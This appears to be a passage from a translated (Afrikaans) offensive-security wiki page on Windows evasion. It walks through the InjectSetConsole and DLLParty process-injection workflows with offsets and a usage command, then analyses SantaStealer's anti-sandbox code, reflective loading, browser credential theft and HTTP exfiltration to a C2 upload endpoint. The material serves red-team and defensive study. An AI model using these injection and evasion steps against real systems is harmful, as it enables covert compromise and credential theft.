Ondanks die beskrywing “benoemde pyp” roep die verwysingsimplementering `CreatePipe` aan, wat ’n **anonieme pyp** skep. Windows implementeer anonieme pype intern met uniek benoemde pypobjekte, maar die PoC kies nie ’n `\\.\pipe\<name>`-pad nie en roep ook nie `CreateNamedPipe` aan nie. Dit skep oorerfbare handvatsels met ’n versteksekuriteitsbeskrywer, plaas die leeshandvatsel in `STARTUPINFO.hStdInput`, stel `STARTF_USESTDHANDLES` in en begin ’n nuwe kindproses met handvaterfenis geaktiveer. Daarom begin hierdie PoC die aangelewerde konsole-uitvoerbare lêer; dit koppel nie sy pyp aan ’n bestaande proses nie.<sup>[[41]](#references)[[42]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="reference-workflow"></span>Verwysingswerkvloei

Die implementering gebruik die volgende ketting:<sup>[[41]](#references)</sup>

1. Skep pare anonieme pype vir die kind se `STDIN` en `STDOUT`. Deaktiveer oorerwing op die twee handvatsels aan die ouerkant en maak die duplikate aan die kind se kant in die ouer toe nadat die proses geskep is.
2. Begin ’n interaktiewe uitvoerbare lêer, soos `netsh.exe` of `nslookup.exe`, met `CREATE_NEW_CONSOLE`. Die kind erf die herlei standaardhandvatsels.
3. Stuur die volledige binêre `rawData`-skikking met `WriteFile` deur die `STDIN`-handvatsel aan die ouerkant. Die konsoleprogram verwerk die grepe en laat ’n kopie in een van sy private toegewyde geheuegebiede agter.
4. Deursoek die kind se adresruimte met `VirtualQueryEx`, lees kandidaat-`MEM_PRIVATE`-gebiede met `ReadProcessMemory` en soek die merker aan die begin van `rawData`.
5. Verander die ontdekte buffer na `PAGE_EXECUTE_READWRITE` met `VirtualProtectEx`.
6. Identifiseer die hooftou, skort dit op, stel `RIP` met `NtSetContextThread` op `found_address + 0x19` en hervat dit.

```powershell
InjectSetConsole.exe C:\Windows\System32\netsh.exe
```

Die aangelewerde implementering is spesifiek vir x64: dit wysig `CONTEXT.Rip`, en die ingebedde loonvrag is x64-skelkode. `rawData` begin met ’n merker van 25 grepe, dus begin die uitvoerbare grepe by die heksadesimale afset `0x19`. Wanneer jy die loonvrag vervang, behou daardie uitleg of werk die merker, soekvektor, skikkingsgrootte en uitvoeringsafset saam by. Die bronkommentaar lys ook `0x0A`, `0x0D` en `0x1A` as ongeldige karakters. Hierdie werkvloei verander nie die kind se teken of voorregte nie.<sup>[[41]](#references)</sup>

Sien [Windows C Payloads](windows-local-privilege-escalation/windows-c-payloads.md) vir klein inheemse hulpprogramme en patrone vir die saamstel van loonvragte.

## <span class="translation-source-anchor" id="thread-pool-callback-dll-injection-without-shellcode-dllparty"></span>Inspuiting van ’n draadpoelterugroep-DLL sonder skelkode (DLLParty)

DLLParty pas draadpoelinspuiting in PoolParty-styl aan sodat ’n bestaande teikenwerker `LoadLibraryA` aanroep, eerder as om ’n ingespuite terugroepstompie uit te voer. Die versendingsprimitief daarvan is ’n `TP_DIRECT`-voltooiing wat by die teikenpoel se I/O-voltooiingspoort in die tou geplaas word. Dit omseil nie prosestoestemmings nie: die PoC roep `OpenProcess(PROCESS_ALL_ACCESS)` aan en benodig leesbare/skryfbare teikengeheue, asook handvatsels vir die werkerfabriek en voltooiingspoort wat gedupliseer kan word.<sup>[[46]](#references)[[47]](#references)</sup>

Op Windows x64 gee die werker ’n wyser na sy stapelgesteunde `TP_CALLBACK_INSTANCE` deur in `RCX`, die eerste terugroepargument. `LoadLibraryA` interpreteer dieselfde wyser as ’n `LPCSTR`. Op die getoetste pad bou `TppWorkerThread` die wyser by `RSP+0x178`, terwyl sy eerste gewone skryfbewerking in daardie objek by `RSP+0x1d0` plaasvind. ’n Nulbeëindigde DLL-pad wat binne hierdie voorvoegsel van 0x58 grepe pas, kan dus aan die begin van die instansie geplaas word sonder om voor versending oorskryf te word. Dit is ’n waarneming wat van die bouweergawe afhang, nie ’n gedokumenteerde waarborg van die Windows-ABI nie.<sup>[[46]](#references)[[47]](#references)</sup>

Die verwysingswerkvloei is:<sup>[[46]](#references)[[47]](#references)</sup>

1. Noem die teiken se handvatsels op met `NtQuerySystemInformation(SystemHandleInformation)` en identifiseer `TpWorkerFactory` deur objeksoorte navraag te doen. Dupliseer ’n werkerfabriekhandvatsel en doen navraag oor `WorkerFactoryBasicInformation`; `StartParameter` gee die afgeleë `TP_POOL`. Slaan fabrieke oor waar `TotalWorkerCount == 0`.
2. Lees `TP_POOL.CompletionPort` en loop deur die poel se private werkerlys. In die getoetste Windows 10 19045 x64-bou (`ntdll.dll 10.0.19041.4842`) is die kop by `pool+0x60`; elke skakel is by `worker+0x10`, dus is die terugroepinstansiegleuf by `worker+0x38` gelyk aan `link+0x28`. Die PoC kontroleer wyserbelyning, wederkerigheid van skakels, poeleienaarskap, nie-nul-draad-ID's, herhaalde nodusse en 'n stabiele lyskop.
3. Skryf die DLL-pad na **elke** herwonne werkergleuf, want enige werker kan die toustaande voltooiing verwerk. Plaas 'n `TP_DIRECT` met `Callback = LoadLibraryA` in skryfbare teikengeheue. Die PoC gebruik `last_slot-0x500` op 'n werkerstapel in plaas van `VirtualAllocEx`; dié afstand is eksperimenteel en mag nie met aktiewe stapeldata bots nie.
4. Dupliseer die teiken se voltooiingspoort-handvatsel en roep `ZwSetIoCompletion(port, remote_direct, 0, 0, 0)` aan. Die afgeleë `TP_DIRECT`-adres is die voltooiingsleutel. 'n Bestaande werker roep dan `LoadLibraryA` aan met sy oorgeskrewe terugroepinstansiewyser en laai 'n DLL waartoe die teiken reeds toegang het.

Die PoC neem 'n teiken-PID (`DLLParty.exe <target_pid>`) en gebruik 'n hardgekodeerde DLL-pad in `DLLParty.cpp`; stel 'n pad in waartoe die teiken toegang het voordat jy 'n x64-uitvoerbare lêer bou. Dit gebruik ook die `LoadLibraryA`-adres van sy eie proses as die afgeleë terugroepfunksie, en aanvaar dus dat dié adres in die teiken geldig is. Die kode kontroleer nie die padlengte teen die 0x58-greepvoorvoegsel nie, en ook nie of die werkerdeursoeking 'n gleuf gevind het voordat die laaste element geïndekseer word nie. Valideer die private afsetwaardes, stapeluitleg en skryfbare spasie vir die teikenbou weer. Die weglating van `CreateRemoteThreadEx`, dopkode en `VirtualAllocEx` skakel nie skryfbewerkings tussen prosesse of DLL-laaitelemetrie uit nie.<sup>[[46]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="santastealer-tradecraft-for-fileless-evasion-and-credential-theft"></span>SantaStealer se werksmetodes vir lêerlose ontduiking en diefstal van geloofsbriewe

SantaStealer (ook bekend as BluelineStealer) wys hoe moderne inligtingsdiewe AV-omseiling, anti-ontleding en toegang tot geloofsbriewe in een werkvloei kombineer.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="keyboard-layout-gating--sandbox-delay"></span>Sleutelborduitleghek en sandboksvertraging

- 'n Opstellingsvlag (`anti_cis`) lys geïnstalleerde sleutelborduitlegte met `GetKeyboardLayoutList`. As 'n Cyrilliese uitleg gevind word, skep die voorbeeld 'n leë `CIS`-merker en beëindig dit voordat die steelfunksies loop. Só ontplof dit nooit in uitgeslote gebiede nie, maar laat dit steeds 'n artefak vir opsporing agter.

```c
HKL layouts[64];
int count = GetKeyboardLayoutList(64, layouts);
for (int i = 0; i < count; i++) {
    LANGID lang = PRIMARYLANGID(HIWORD((ULONG_PTR)layouts[i]));
    if (lang == LANG_RUSSIAN) {
        CreateFileA("CIS", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        ExitProcess(0);
    }
}
Sleep(exec_delay_seconds * 1000); // config-controlled delay to outlive sandboxes
```

### <span class="translation-source-anchor" id="layered-check_antivm-logic"></span>Gelaagde `check_antivm`-logika

- Variant A loop deur die prosesselys, bereken 'n pasgemaakte rolsomtjek vir elke naam en vergelyk dit met ingebedde bloklyste vir ontfouters/sandbokse; dit herhaal die somtjek vir die rekenaarnaam en kontroleer werkgidse soos `C:\analysis`.
- Variant B ondersoek stelseleienskappe (minimum aantal prosesse, onlangse looptyd), roep `OpenServiceA("VBoxGuest")` aan om VirtualBox-byvoegings op te spoor en doen tydmetings rondom slaaptye om stap-vir-stap-uitvoering te bespeur. Enige positiewe treffer staak die uitvoering voordat modules begin.

### <span class="translation-source-anchor" id="fileless-helper--double-chacha20-reflective-loading"></span>Lêerlose helper en dubbele ChaCha20-reflektiewe laai

- Die hoof-DLL/EXE bevat 'n Chromium-helper vir geloofsbriewe wat óf na skyf geskryf óf met die hand in die geheue gekarteer word; in lêerlose modus los die helper self invoere en herlokasies op, sodat geen helperartefakte geskryf word nie.
- Dié helper stoor 'n tweedefase-DLL wat twee keer met ChaCha20 geënkripteer is (twee 32-greep-sleutels plus 12-greep-noncewaardes). Ná albei rondtes laai dit die binêre data reflektief (geen `LoadLibrary` nie) en roep dit die uitvoerfunksies `ChromeElevator_Initialize/ProcessAllBrowsers/Cleanup` aan, wat afgelei is van [ChromElevator](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption).<sup>[[25]](#references)</sup>
- Die ChromElevator-roetines gebruik reflektiewe prosesuitholling met direkte stelseloproepings om in 'n aktiewe Chromium-blaaier in te spuit, AppBound Encryption-sleutels te erf en wagwoorde/koekies/kredietkaartbesonderhede direk uit SQLite-databasisse te ontsyfer, ondanks ABE-verharding.


### <span class="translation-source-anchor" id="modular-in-memory-collection--chunked-http-exfil"></span>Modulêre in-geheue-versameling en HTTP-eksfiltrasie in stukke

- `create_memory_based_log` itereer deur ’n globale `memory_generators`-funksiewysertabel en begin een draad per geaktiveerde module (Telegram, Discord, Steam, skermkiekies, dokumente, blaaieruitbreidings, ens.). Elke draad skryf resultate na gedeelde buffers en rapporteer sy lêertelling ná ’n aansluitingsvenster van ongeveer 45 s.
- Wanneer alles klaar is, word dit met die staties gekoppelde `miniz`-biblioteek as `%TEMP%\\Log.zip` saamgepers. `ThreadPayload1` wag dan 15 s en stuur die argief in stukke van 10 MB via HTTP POST na `http://<C2>:6767/upload`, waar dit ’n blaaier se `multipart/form-data`-grens (`----WebKitFormBoundary***`) namaak. Elke stuk voeg `User-Agent: upload`, `auth: <build_id>`, opsioneel `w: <campaign_tag>`, by, en die laaste stuk voeg `complete: true` by sodat die C2 weet dat die heropbou voltooi is.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Gevorderde ontduikingstegnieke: presisie-module-stomping](https://medium.com/@toneillcodes/advanced-evasion-tradecraft-precision-module-stomping-b51feb0978fe)
- [2] [toneillcodes/windows-process-injection](https://github.com/toneillcodes/windows-process-injection)
- [3] [Kristalstel – blog](https://rastamouse.me/crystal-kit/)
- [4] [rasta-mouse/Crystal-Kit](https://github.com/rasta-mouse/Crystal-Kit)
- [5] [Elastic – Oproepstapels: nie meer gratis passe vir wanware nie](https://www.elastic.co/security-labs/call-stacks-no-more-free-passes-for-malware)
- [6] [Crystal Palace – dokumentasie](https://tradecraftgarden.org/docs.html)
- [7] [simplehook – voorbeeld](https://tradecraftgarden.org/simplehook.html)
- [8] [stackcutting – voorbeeld](https://tradecraftgarden.org/stackcutting.html)
- [9] [Draugr – vervalsing van oproepstapels-PIC](https://github.com/NtDallas/Draugr)
- [10] [Unit42 – Nuwe infeksieketting en ConfuserEx-gebaseerde verduistering vir DarkCloud Stealer](https://unit42.paloaltonetworks.com/new-darkcloud-stealer-infection-chain/)
- [11] [Synacktiv – Moet jy jou nulvertroue vertrou? Omseiling van Zscaler se houdingskontroles](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [12] [Check Point Research – Voor ToolShell: ’n Verkenning van Storm-2603 se vorige lospryswarebedrywighede](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [13] [Hexacorn – DLL ForwardSideLoading: Misbruik van aangestuurde uitvoere](https://www.hexacorn.com/blog/2025/08/19/dll-forwardsideloading/)
- [14] [Windows 11-inventaris van aangestuurde uitvoere (apis_fwd.txt)](https://hexacorn.com/d/apis_fwd.txt)
- [15] [Microsoft Learn – Soekvolgorde vir dinamiese skakelbiblioteke](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [16] [Microsoft Learn – Prosesbeveiliging en toegangsregte](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights)
- [17] [Microsoft – EKU-verwysing (MS-PPSEC)](https://learn.microsoft.com/openspecs/windows_protocols/ms-ppsec/651a90f3-e1f5-4087-8503-40d804429a88)
- [18] [Sysinternals – Prosesmonitor](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [19] [CreateProcessAsPPL-lanseerder](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [20] [Zero Salarium – EDR's teenwerk met die steun van Protected Process Light (PPL)](https://www.zerosalarium.com/2025/08/countering-edrs-with-backing-of-ppl-protection.html)
- [21] [Zero Salarium – Breek deur Windows Defender se beskermende dop met die vouerherleidingstegniek](https://www.zerosalarium.com/2025/09/Break-Protective-Shell-Windows-Defender-Folder-Redirect-Technique-Symlink.html)
- [22] [Microsoft – verwysing vir die mklink-opdrag](https://learn.microsoft.com/windows-server/administration/windows-commands/mklink)
- [23] [Check Point Research – Onder die suiwer sluier: Van RAT tot bouer tot kodeerder](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [24] [Rapid7 – SantaStealer kom dorp toe: ’n Nuwe, ambisieuse inligtingsdief](https://www.rapid7.com/blog/post/tr-santastealer-is-coming-to-town-a-new-ambitious-infostealer-advertised-on-underground-forums)
- [25] [ChromElevator – Chrome App Bound-enkripsie-ontsyfering](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)
- [26] [Check Point Research – GachiLoader: Verslaan Node.js-wanware met API-nasporing](https://research.checkpoint.com/2025/gachiloader-node-js-malware-with-api-tracing/)
- [27] [Slaap Skoonheid: Sit Adaptix aan die slaap met Crystal Palace](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty/)
- [28] [SensePost – Prosesparametervergiftiging](https://sensepost.com/blog/2026/process-parameter-poisoning/)
- [29] [Orange Kuberverdediging – p3-laaier](https://github.com/Orange-Cyberdefense/p3-loader)
- [30] [Slaap Skoonheid II: CFG, CET en stapelvervalsing](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty-ii)
- [31] [Ekko-slaapverdoeseling](https://github.com/Cracked5pider/Ekko)
- [32] [SysWhispers4 – GitHub](https://github.com/JoasASantos/SysWhispers4)
- [33] [blog.xpnsec.com - Verberg jou Dotnet Etw](https://blog.xpnsec.com/hiding-your-dotnet-etw)
- [34] [repnz/etw-providers-docs](https://github.com/repnz/etw-providers-docs)
- [35] [trustedsec.com - Misbruik van Chrome Remote Desktop in Rooispanbedrywighede: ’n Praktiese gids](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide)
- [36] [Check Point Research - BTR Reforged: Wapenmaak van Defender se herstelbestuurder as ’n kernbewerkingsprimitief](https://research.checkpoint.com/2026/btr-reforged-weaponizing-defenders-remediation-driver-as-a-kernel-operation-primitive/)
- [37] [Stort-GUY - BTR_CLI](https://github.com/Dump-GUY/BTR_CLI)
- [38] [MDSec Function Peekaboo-bykomende kode](https://github.com/mdsecactivebreach/functionpeekaboo)
- [39] [MDSec - Function Peekaboo: Skep selfmaskerende funksies met LLVM](https://mdsec.co.uk/2025/10/function-peekaboo-crafting-self-masking-functions-using-llvm/)
- [40] [Microsoft Leer - VirtualProtect](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect)
- [41] [TwoSevenOneT - InjectSetConsole-bronkode](https://github.com/TwoSevenOneT/InjectSetConsole)
- [42] [Microsoft Learn - CreatePipe-funksie](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-createpipe)
- [43] [Microsoft Learn - Skep ’n kindproses met herlei invoer en uitvoer](https://learn.microsoft.com/en-us/windows/win32/procthread/creating-a-child-process-with-redirected-input-and-output)
- [44] [Praetorian - GhostPack Necromancy: Herbou van C#-nutsgoed met WasmForge](https://praetorian.com/blog/wasmforge-csharp-ghostpack-edr-evasion)
- [45] [WasmForge - Samestelling van C#- / .NET-projekte](https://github.com/praetorian-inc/wasmforge/blob/main/docs/CSHARP.md)
- [46] [DLLParty-bewys van konsep en bronkode](https://github.com/epersic/DLLParty)
- [47] [DLLParty — Misbruik van draadpoelinternals vir dopkodevrye DLL-inspuiting](https://medium.com/@persic.eno/dllparty-abusing-thread-pool-internals-for-shellcodeless-dll-injection-7c84106f7745)
- [48] [EMBER2024-maatstafdatastel en thrember-nutsgoed](https://github.com/FutureComputing4AI/EMBER2024)
- [49] [Gebruik van EMBER2024 om rooispan-implante te evalueer](https://mez0.cc/posts/evaluating-implants-with-ember/)
- [50] [MSec Operations – Ontduiking van masjienleer-gebaseerde opsporing](https://msecops.de/blog/posts/ml-evasion/)
- [51] [Kaspersky Securelist – NetamLoader, ’n XAML-gebaseerde .NET-laairaamwerk](https://securelist.com/netamloader/121676)
- [52] [Microsoft Learn – AMSI_RESULT-enumerasie](https://learn.microsoft.com/en-us/windows/win32/api/amsi/ne-amsi-amsi_result)
- [53] [Microsoft Learn – IAntimalware::Scan-metode](https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-iantimalware-scan)
- [54] [Zscaler ThreatLabz - Tegniese ontleding van 2CLoader](https://zscaler.com/blogs/security-research/2cloader-new-malware-loader-delivering-vidar-and-remus)
- [55] [Oorsig van tprtdll-inspuiting en uitvoer-inventaris](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/README.md)
- [56] [Bewys van konsep vir selfinspuiting met ’n vertroude tweeling](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_self.cpp)
- [57] [Bewys van konsep vir kruisprosesinspuiting met ’n vertroude tweeling](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_cross.cpp)
- [58] [Navorsingsartikel oor ScriptBlock-smokkelary](https://www.mdpi.com/2624-800X/4/2/8)
- [59] [BC-SECURITY ScriptBlock-smokkel PowerShell PoC](https://github.com/BC-SECURITY/ScriptBlock-Smuggling/blob/main/ScriptBlockSmuggling.ps1)
- [60] [iPurple ScriptBlock Smuggling-skrywe](https://ipurple.team/2026/11/11/scriptblock-smuggling/)

{{#include ../banners/hacktricks-training.md}}
